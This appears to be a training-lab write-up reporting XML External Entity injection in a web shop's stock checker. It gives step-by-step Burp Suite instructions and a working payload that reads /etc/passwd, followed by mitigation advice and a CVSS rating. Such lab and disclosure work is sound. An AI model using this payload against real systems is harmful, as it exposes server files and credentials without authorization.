# <span style="color:#1a365d;">Title: XML External Entity Injection in Stock Checker Allowing Retrieval of Local Files</span>

## <span style="color:#2b6cb0;">Description</span>
The application is vulnerable to XML External Entity (XXE) injection in the stock checker API. The XML parser processes external entities in DOCTYPE declarations without disabling them. An attacker can construct a payload containing a system entity that maps to sensitive server files.

The application parses the stock check XML data:

<stockCheck><productId>1</productId><storeId>1</storeId></stockCheck>

By defining a system entity reference &xxe; mapped to /etc/passwd, an attacker can extract local file contents.

## <span style="color:#2b6cb0;">Steps to Exploit</span>
1. Select a product and click 'Check stock'.
2. Intercept the POST request in Burp Suite and send to Repeater.
3. Insert a DOCTYPE declaration defining a system entity: <!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
4. Replace the <productId> value with &xxe;.
5. Send the request.
6. Observe the contents of the /etc/passwd file in the response.

## <span style="color:#2b6cb0;">Proof of Concept</span>
The request to check the stcok of a product uses a XML object:



![img](images/Lab_05_XXE_File_Retrieval/2.png)


Tha payload used is:

```
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE foo [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]>
<stockCheck>
	<productId>
		&xxe;
	</productId>
	<storeId>
		1
	</storeId>
</stockCheck>
```



![img](images/Lab_05_XXE_File_Retrieval/3.png)


## <span style="color:#2b6cb0;">Impact</span>
• Disclosure of sensitive system files and configuration details.
• Exposure of application code and credentials.

## <span style="color:#2b6cb0;">Mitigation / Remediation</span>
1. Disable external entity resolution (XXE) and DTD processing in all XML parsers.
2. In Java/Python/PHP XML configurations, disable external-general-entities and external-parameter-entities.


## <span style="color:#2b6cb0;">CVSS Score</span>
CVSS v3.1 Score: 7.5 (High)
Vector: CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:N/A:N

## <span style="color:#2b6cb0;">CVSS Justification</span>
Attack Vector: Network (Exploitable remotely through a web request)
Attack Complexity: Low (No special conditions required)
Privileges Required: None (Attacker does not need Authentication)
User Interaction: None (No user action required)
Scope: Unchanged (Impact remains within the application)
Confidentiality Impact: High (Unauthorized access to critical local files)
Integrity Impact: None (No modification of data)
Availability Impact: None (No service disruption observed)
